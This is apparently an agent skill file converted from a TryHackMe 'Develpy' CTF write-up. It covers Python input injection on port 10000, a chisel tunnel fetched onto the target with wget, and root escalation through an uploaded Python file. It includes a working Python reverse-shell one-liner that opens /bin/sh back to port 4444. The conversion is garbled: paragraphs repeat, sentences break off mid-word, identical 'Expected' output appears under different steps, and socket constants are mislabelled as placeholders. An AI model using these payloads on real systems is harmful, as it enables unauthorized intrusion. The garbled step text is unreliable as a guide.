---
id: challenge-develpy-8f99ab
name: Develpy
description: Welcome to my another writeup! In this TryHackMe Develpy room, there are tons of stuff that's worth learning! Without further ado, let's dive in.
category: web
triggers: [develpy, command_injection, tryhackme]
tools: [nmap, wget, netcat, socat, python, strings, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-f0811266f57f
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Develpy

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-f0811266f57f.json` (`TECH-73C2632EC0F63CD1`)
**Source validation:** `imported`

## When to use

- Develpy
- command_injection
- TryHackMe

## Steps

### 1. Port 10000

nc connection: Looks like this port is doing pinging a machine. Hmm... What if there is no input sanitization? We trigger a python error! Also, we did saw it's code a little bit: So, we can guess what it's doing: Documented artifact: ┌──(root💀siunam)-[~/ctf/thm/ctf/Develpy] └─# nc -nv $RHOSTS 10000 (UNKNOWN) [{target_ip}] 10000 (webmin) open Private 0days Please enther number of exploits to send??: 4 Exploit started, attacking target (tryhackme.com)... Exploiting tryhackme internal network: beacons_seq=1 ttl=1337 time=0.018 ms Exploiting tryhackme internal network: beacons_seq=2 ttl=1337 time=0.052 ms Exploiting tryhackme internal network: beacons_seq=3 ttl=1337 time=0.098 ms Exploiting tryhackme internal network: beacons_seq=4 ttl=1337 time=0.02 ms

### 2. Port 10000 (command 2)

nc connection: Looks like this port is doing pinging a machine. Hmm... What if there is no input sanitization? We trigger a python error! Also, we did saw it's code a little bit: So, we can guess what it's doing: Documented artifact: ┌──(root💀siunam)-[~/ctf/thm/ctf/Develpy] └─# nc -nv $RHOSTS 10000 (UNKNOWN) [{target_ip}] 10000 (webmin) open Private 0days Please enther number of exploits to send??: 1' Traceback (most recent call last): File "./exploit.py", line 6, in num_exploits = int(input(' Please enther number of exploits to send??: ')) File "", line 1 1' ^ SyntaxError: EOL while scanning string literal

### 3. Port 10000 (command 3)

nc connection: Looks like this port is doing pinging a machine. Hmm... What if there is no input sanitization? We trigger a python error! Also, we did saw it's code a little bit: So, we can guess what it's doing:

```python
num_exploits = int(input(' Please enther number of exploits to send??: '))
```

### 4. king to root

In listing all listening ports via netstat, we can see that port 8080 is open on localhost: Let's do a local port forwarding via chisel: Transfer chisel to the target machine: Setup a server listener on port 8888: Connect to the server listener via client mode: Nmap the port: Looks like it's a HTTP service! Let's go to http://localhost:8001 to see what is it: A website's backend written in python... Maybe django or flask? Anyways, it has a upload function! Maybe we can upload a python reverse sh Documented artifact: ┌──(root💀siunam)-[/opt/chisel] └─# python3 -m http.server 80 Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ... king@ubuntu:~$ wget http://{target_ip}/chiselx64 -O /tmp/chisel;chmod +x /tmp/chisel

**Expected:** king@ubuntu:~$ netstat -tunlp [...] Proto Recv-Q Send-Q Local Address Foreign Address State PID/Program name tcp 0 0 127.0.0.1:8080 0.0.0.0:* LISTEN - ... ┌──(root💀siunam)-[/opt/chisel] └─# ./chiselx64 server -p 8888 --reverse ... king@ubuntu:~$ /tmp/chisel client {target_ip}:8888 R:8001:127.0.0.1:8080 ... ┌──(root💀siunam)-[~/ctf/thm/ctf/Develpy] └─# nmap -sT -T4 -sC -sV -p8001 127.0.0.1 [...] PORT STATE SERVICE VERSION 8001/tcp open vcom-tunnel? | fingerprint-strings: | FourOhFourRequest: | HTT

### 5. king to root (command 2)

In listing all listening ports via netstat, we can see that port 8080 is open on localhost: Let's do a local port forwarding via chisel: Transfer chisel to the target machine: Setup a server listener on port 8888: Connect to the server listener via client mode: Nmap the port: Looks like it's a HTTP service! Let's go to http://localhost:8001 to see what is it: A website's backend written in python... Maybe django or flask? Anyways, it has a upload function! Maybe we can upload a python reverse sh

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{target_ip}",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);
```

**Expected:** king@ubuntu:~$ netstat -tunlp [...] Proto Recv-Q Send-Q Local Address Foreign Address State PID/Program name tcp 0 0 127.0.0.1:8080 0.0.0.0:* LISTEN - ... ┌──(root💀siunam)-[/opt/chisel] └─# ./chiselx64 server -p 8888 --reverse ... king@ubuntu:~$ /tmp/chisel client {target_ip}:8888 R:8001:127.0.0.1:8080 ... ┌──(root💀siunam)-[~/ctf/thm/ctf/Develpy] └─# nmap -sT -T4 -sC -sV -p8001 127.0.0.1 [...] PORT STATE SERVICE VERSION 8001/tcp open vcom-tunnel? | fingerprint-strings: | FourOhFourRequest: | HTT

### 6. king to root (command 3)

In listing all listening ports via netstat, we can see that port 8080 is open on localhost: Let's do a local port forwarding via chisel: Transfer chisel to the target machine: Setup a server listener on port 8888: Connect to the server listener via client mode: Nmap the port: Looks like it's a HTTP service! Let's go to http://localhost:8001 to see what is it: A website's backend written in python... Maybe django or flask? Anyways, it has a upload function! Maybe we can upload a python reverse sh

```bash
python /root/company/media/*.py
```

**Expected:** king@ubuntu:~$ netstat -tunlp [...] Proto Recv-Q Send-Q Local Address Foreign Address State PID/Program name tcp 0 0 127.0.0.1:8080 0.0.0.0:* LISTEN - ... ┌──(root💀siunam)-[/opt/chisel] └─# ./chiselx64 server -p 8888 --reverse ... king@ubuntu:~$ /tmp/chisel client {target_ip}:8888 R:8001:127.0.0.1:8080 ... ┌──(root💀siunam)-[~/ctf/thm/ctf/Develpy] └─# nmap -sT -T4 -sC -sV -p8001 127.0.0.1 [...] PORT STATE SERVICE VERSION 8001/tcp open vcom-tunnel? | fingerprint-strings: | FourOhFourRequest: | HTT

## Placeholders to review

`AF_INET`, `SOCK_STREAM`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
